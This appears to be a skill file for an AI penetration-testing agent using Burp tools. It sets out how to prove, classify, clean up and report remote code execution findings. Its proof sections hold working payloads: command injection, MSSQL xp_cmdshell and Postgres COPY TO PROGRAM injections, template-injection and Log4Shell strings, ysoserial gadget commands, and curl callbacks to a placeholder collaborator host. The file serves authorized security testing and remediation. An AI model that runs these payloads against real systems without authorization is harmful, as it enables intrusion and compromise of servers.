---
skill: remote-code-execution
name: Remote Code Execution (RCE) Testing (Consolidator)
version: 1.0.0
category: injection
severity: critical
owasp: [A03:2021]
cwe: [CWE-94, CWE-78, CWE-502, CWE-917]
tags: [vapt, rce, consolidator, outcome]
mcp_tools: [send_http1_request, send_http2_request, get_proxy_history, get_sitemap, set_active_editor_contents, send_burp_collaborator, get_burp_collaborator_interactions]
inputs: [target, endpoints, test_user]
outputs: [findings.json, poc/, evidence/]
---

# Remote Code Execution (RCE) — Consolidator

## Purpose
**Outcome-focused skill.** Consolidates proof of remote code execution
across all techniques — OS command injection, code injection,
expression language injection, deserialization, LFI→RCE, RFI, SSI
`#exec`, arbitrary file write to webshell, request smuggling →
internal RCE, etc.

This skill does **not** introduce new payloads. It provides:
- A **single methodology** for classifying and consolidating RCE
  findings.
- A **consistency template** for `findings.json`.
- A **proof standard** (what counts as RCE, how to redact).
- A **decision tree** for picking the right specialist skill per
  surface.

Use this skill when a client asks "can you get RCE?" as a single
outcome, or when you've found RCE via multiple techniques and need
to report them consistently.

## Cross-references (techniques that yield RCE)
- `09-os-command-injection` — shell command injection
- `40-expression-language-injection` — SpEL / OGNL / MVEL / EL / SSTI
- `41-code-injection` — eval / exec / dynamic includes
- `81-local-file-inclusion` — LFI → RCE via log poison / wrapper /
  session poison
- `82-remote-file-inclusion` — RFI → RCE
- `84-arbitrary-file-write` — webshell write
- `86-zip-slip` — traversal write → webshell
- `90-http-request-smuggling` — smuggle to internal RCE
- `93-ssi-injection` — `#exec cmd` / `#exec cgi`
- `94-insecure-deserialization` — Java / PHP / Python / .NET / Ruby /
  Node gadget chains
- `60-broken-object-property-level-authorization` + `59-mass-assignment` —
  for privileged code exec (rare)
- `83-arbitrary-file-read` + `84` — source read → exploit chain
- `38-http-header-injection-v2` — Log4Shell JNDI
- `89-open-redirect` — rarely chains (SSRF adjacency)

## When to Use
- Client asks "can you get RCE?" (outcome, single finding).
- You've confirmed RCE via multiple techniques and need to consolidate.
- Report needs a "proof of RCE" section with standardised evidence.
- Pentest engagement where "RCE risk" is a key deliverable.

## Preconditions & Signals
- Any of the specialist skills above confirmed RCE-class impact.
- Command output visible in response.
- OOB callback received (DNS / HTTP / LDAP / RMI).
- File write to webroot that yields executable content.
- Deserialization gadget triggering command.
- Smuggled request to internal service.
- Template/EL expression executed.

## Agent Workflow

### Phase 0 — Consolidate from specialists
1. **List all confirmed RCE findings** from any specialist.
   - Root cause (e.g., "OS command injection in `/ping?host=`")
   - Technique (direct command / OOB / LFI→RCE / deserialize)
   - Proof type (output visible / OOB callback / file write +
     execute)
   - Impact class (server RCE / limited / partial)
   - Affected component (web app / internal service / template engine)

2. **Deduplicate** — one finding per root cause.
   - Same vulnerability exploited two ways = one finding.
   - Two different injection points = two findings.
   - LFI in `/a` + LFI in `/b` = two findings.

### Phase 1 — Classify RCE type
3. **Classify by execution context**:
   - **Web server / app process** (most common) — RCE as web user.
   - **Database server** — `xp_cmdshell` (MSSQL), `COPY PROGRAM`
     (Postgres), `sys_exec` (MySQL UDF), `Java stored procedure`
     (Oracle).
   - **Internal service** — via smuggled request or SSRF.
   - **Client-side** — no, that's `96-local-code-execution`.
   - **Container / pod** — RCE in container, but pod-escaped?
4. **Classify by privilege**:
   - Web user (`www-data`, `nginx`, `tomcat`) — usually limited.
   - Root — full system compromise.
   - Container — namespace-isolated, but mounts may leak host.
5. **Classify by persistence**:
   - One-shot RCE (command injection) — no persistence.
   - Webshell written — persistence, cleanup required.
   - Deserialization — no persistence unless webshell.
   - Cron / bashrc — persistence (do NOT do on production).

### Phase 2 — Proof standard
6. **RCE proof criteria** (all findings must have at least one):
   - **Output visible** — `id`, `whoami`, `hostname`, `uname -a`
     output returned in response.
   - **OOB callback** — DNS or HTTP to collaborator with canary.
   - **File write + execute** — write a file, then execute it.
   - **Blind time-based** — `sleep 5` adds 5s; not RCE proof by
     itself, needs one of above.
7. **NOT sufficient** for RCE proof:
   - "The server returned an error" — not RCE.
   - "The payload was accepted" — not RCE.
   - "The response time changed" — timing only.
   - "There was a 500 error" — not RCE.
8. **Canary token** — include a random marker in OOB payloads:
   ```
   curl http://COLLAB/rce-<random>
   ```
   Confirms it was your request, not coincidence.

### Phase 3 — Redaction & safety
9. **Redact** outputs that reveal sensitive info:
   - Username can be shown.
   - Hostname can be shown (partially redacted).
   - Files: show first line only.
   - Environment: redact secrets.
   - Do not dump `/etc/shadow`.
   - Do not show internal IPs beyond what's needed for proof.
10. **Cleanup**:
    - Delete any webshells written.
    - Revert any file modifications.
    - Note cleanup in report (what was cleaned).

### Phase 4 — Chain analysis
11. **Post-RCE escalation** (report as scenario, do not execute):
    - Web user → local privilege escalation?
    - Container → host escape via `/proc`, mounts?
    - Web user → lateral movement to DB?
    - Web user → secrets from env?
    - Web user → read source / config → further bugs?
12. **Impact assessment**:
    - Data disclosure (DB, files, secrets).
    - Availability (DoS via `kill`, disk fill).
    - Integrity (write files, modify DB).
    - Lateral movement (internal services, LDAP, etc.).

### Phase 5 — Template
13. **Use this template for `findings.json`**:
    ```json
    {
      "finding_id": "RCE-001",
      "title": "Remote Code Execution via OS command injection",
      "severity": "critical",
      "cvss": 9.8,
      "endpoint": "https://target/ping",
      "parameter": "host",
      "technique": "command-injection",
      "context": "web-server",
      "privilege": "www-data",
      "proof": {
        "type": "output",
        "payload": "127.0.0.1; id",
        "output": "uid=33(www-data) gid=33(www-data) groups=33(www-data)",
        "evidence_file": "evidence/rce-001-id.txt"
      },
      "poc_files": ["poc/rce-001.http"],
      "impact": "Arbitrary command execution as web user; potential lateral movement, secret disclosure",
      "cleanup": "No persistent artifacts (one-shot command)",
      "cross_ref": ["09-os-command-injection"]
    }
    ```
14. **Write `poc/<finding_id>.http`** — raw request file.
15. **Write `evidence/<finding_id>.<proof>.txt`** — raw response +
    proof output.

## Payload Library

This skill **does not** add payloads. Use specialist payloads:

| If you observe... | Load skill | Payload source |
|---|---|---|
| Shell metachars in param | `09` | command injection payloads |
| `eval` / `exec` / `Function` in code | `41` | eval payloads |
| `${7*7}` → `49` | `40` | EL payloads |
| `O:` / `rO0AB` base64 blob | `94` | gadget chains |
| `?page=` include-like | `81` | LFI → RCE (log poison / wrappers) |
| `?page=http://` include | `82` | RFI |
| Upload accepts `.php` | `75`/`77` | webshell |
| `<!--#exec` in input | `93` | SSI `#exec` |
| `.zip` upload | `86` | zip slip → webshell |
| `CL` + `TE` accepted | `90` | smuggle to internal |
| `${jndi:ldap://...}` logged | `38` | Log4Shell |

**Proof commands (safe, standardised)**
```
id
whoami
hostname
uname -a
cat /etc/hostname
echo RCE_PROOF_<random>
curl http://COLLAB/rce-<random>
nslookup COLLAB
ping -c 1 COLLAB
```

**Proof commands (Windows)**
```
whoami
hostname
ver
echo RCE_PROOF_<random>
powershell -c "iwr http://COLLAB/rce-<random>"
```

**Proof commands (DB — MSSQL)**
```
'; EXEC xp_cmdshell 'whoami'--
'; EXEC xp_cmdshell 'ping -n 1 COLLAB'--
```

**Proof commands (DB — Postgres, superuser)**
```
'; COPY (SELECT '') TO PROGRAM 'curl http://COLLAB/rce'--
```

**Proof commands (DB — Oracle, Java)**
```
-- Java stored procedure via DBMS_JAVA
```

**OOB proof — DNS**
```
curl http://COLLAB/rce-<random>         (HTTP)
nslookup COLLAB                          (DNS)
```

**OOB proof — LDAP (Log4Shell)**
```
${jndi:ldap://COLLAB/rce-<random>}
```

**Output proof — direct**
```http
GET /ping?host=127.0.0.1;id HTTP/1.1
Host: target
```
Response body:
```
PING 127.0.0.1 ...
uid=33(www-data) gid=33(www-data) groups=33(www-data)
```

**Output proof — via data exfil**
```
127.0.0.1; cat /etc/hostname
```

**Output proof — limited output**
```
127.0.0.1; id 2>&1
```

**Output proof — blind (write to accessible file)**
```
127.0.0.1; id > /tmp/rce-proof.txt
```
Then read `/tmp/rce-proof.txt` via `80` / `83`.

**Proof via file write + execute (webshell)**
```
1. Upload shell.php → shell.php in webroot.
2. GET /shell.php?c=id → output.
```

**Proof via deserialization**
```bash
# URLDNS confirm
java -jar ysoserial.jar URLDNS "http://COLLAB/rce" | base64
# RCE confirm
java -jar ysoserial.jar CommonsCollections1 "curl http://COLLAB/rce" | base64
```

**Proof via template injection**
```
${T(java.lang.Runtime).getRuntime().exec('id')}
{{7*7}}
{{config.__class__.__init__.__globals__['os'].popen('id').read()}}
```

## Detection & Validation
| Signal | Meaning |
|---|---|
| `id` output in response | RCE confirmed (web user) |
| `whoami` output | RCE confirmed |
| `hostname` output | RCE confirmed |
| OOB callback to collaborator | RCE confirmed (blind) |
| File write + execute | RCE confirmed |
| Deserialization gadget → command | RCE confirmed |
| Smuggled request to internal → command | RCE confirmed |
| EL expression executes | RCE confirmed |
| Template injection executes | RCE confirmed |

## False Positives
- Output reflects payload as text (e.g., error message) — not RCE.
- Response time change → timing, not RCE.
- "Server error" on payload → 500, not RCE.
- Payload blocked by WAF → not RCE.
- Command runs but in a sandboxed context with no impact — still
  RCE, report with context.
- Command runs but container has no useful access — still RCE, note
  impact limits.

## Burp MCP Hooks
- `send_http1_request` for each specialist payload.
- `set_active_editor_contents` for raw payloads (binary, unusual
  headers).
- `send_burp_collaborator` for OOB confirm.
- `get_burp_collaborator_interactions` to confirm callbacks.
- `get_proxy_history` to consolidate findings.
- **Standardise proof**: after confirming RCE, re-run with a canary
  token so the finding evidence is clean.

## Reporting

### RCE finding template
```
Finding: Remote Code Execution via <technique>

Endpoint: <URL>
Parameter: <name>
Method: <GET/POST/...>

Root cause:
  <one-paragraph description of the vulnerability>

Technique:
  <command injection / deserialization / template injection / ...>

Proof:
  Request:
    <raw request>
  Response (relevant excerpt):
    <output / callback log>
  Canary:
    <unique marker>

Impact:
  - Arbitrary command execution as <user>
  - <privilege escalation potential>
  - <data disclosure>
  - <lateral movement>

Cleanup:
  <any files written, sessions created, cron entries>

Severity: Critical
CVSS: 9.8 (AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:H/A:H)
Cross-reference: <specialist skill>
```

## Remediation
- **Per technique** — use the remediation from the specialist skill.
- **General**:
  - Never pass user input to OS commands / eval / exec / include.
  - Use parameterised APIs (subprocess with args, not shell).
  - Patch all frameworks / libraries.
  - Remove debug / internal endpoints.
  - Run with least privilege.
  - Sandbox execution (separate process, no shell, limited env).
  - Container isolation with read-only filesystem, no caps.
  - WAF as defence-in-depth, not sole defence.
  - Monitor for command-execution patterns.
  - Log and alert on suspicious payloads.
  - Rotate secrets if RCE was possible (assume compromise).

## Safety & Rules
- Authorized scope only.
- Use test account.
- **Proof only** — `id`, `whoami`, `hostname`, `uname -a`, `curl
  COLLAB`, `nslookup COLLAB`.
- **Never** run destructive commands (`rm`, `mkfs`, `shutdown`,
  `reboot`, `kill -9 1`, `DROP TABLE`).
- **Never** pivot or persist — no `authorized_keys`, no cron, no
  bashrc modification on production.
- **Never** establish outbound reverse shell to real hosts — use
  collaborator canary only.
- **Never** exfiltrate real user data — redact in report.
- **Clean up immediately** — delete webshells, revert file changes.
- **Document cleanup** in report.
- **Stop at proof** — do not enumerate files or services beyond
  proof.
- Log every request with timestamp.
- If RCE is found, report as **critical** and recommend immediate
  remediation + incident response.

## References
- OWASP: "OS Command Injection" · "Code Injection" · "Deserialization"
- CWE-94 / CWE-78 / CWE-502 / CWE-917
- PortSwigger: "RCE" research
- HackerOne disclosures: RCE writeups

## Card

```markdown
---
skill: remote-code-execution
card: true
full: full/95-remote-code-execution.md
severity: critical
---
# Remote Code Execution (RCE) — Card

## Purpose
Consolidator — single outcome "RCE" with standardised proof across
all techniques.

## Load when
- Client asks "can you get RCE?"
- Multiple RCE findings need consolidation
- Report needs "proof of RCE" section

## Signals
- Any specialist skill confirms command execution
- Output visible in response (id/whoami)
- OOB callback received
- Webshell written + executed

## Proof standard (all required)
| Proof type | Example |
|---|---|
| Output visible | `id` → `uid=33(www-data)` |
| OOB callback | `curl http://COLLAB/rce-<rand>` |
| File write + execute | Upload shell.php → `id` |
| Canary | `<random>` in payload |

## NOT sufficient
- "500 error" on payload
- Timing change only (need output or OOB)
- "Payload accepted" without execution

## Specialist dispatch
| Surface | Load |
|---|---|
| Command metachars | `09` |
| eval/exec | `41` |
| `${7*7}` | `40` |
| `rO0AB` / `O:` | `94` |
| `?page=` include | `81` / `82` |
| `.php` upload | `75`/`77` |
| `<!--#exec` | `93` |
| `.zip` upload | `86` |
| CL+TE | `90` |
| Log4Shell | `38` |

## MCP tools
`send_http1_request`, `set_active_editor_contents`,
`send_burp_collaborator`, `get_burp_collaborator_interactions`.

## Confirmed when
- `id`/`whoami` output in response → confirmed
- OOB callback received → confirmed
- Webshell executes → confirmed

## Load full skill for
- Finding template (findings.json)
- Proof standard & redaction
- Cleanup discipline
- Chain impact assessment

## Cross-refs
- All RCE-capable skills: `09`, `40`, `41`, `81`, `82`, `84`, `86`,
  `90`, `93`, `94`, `38`
```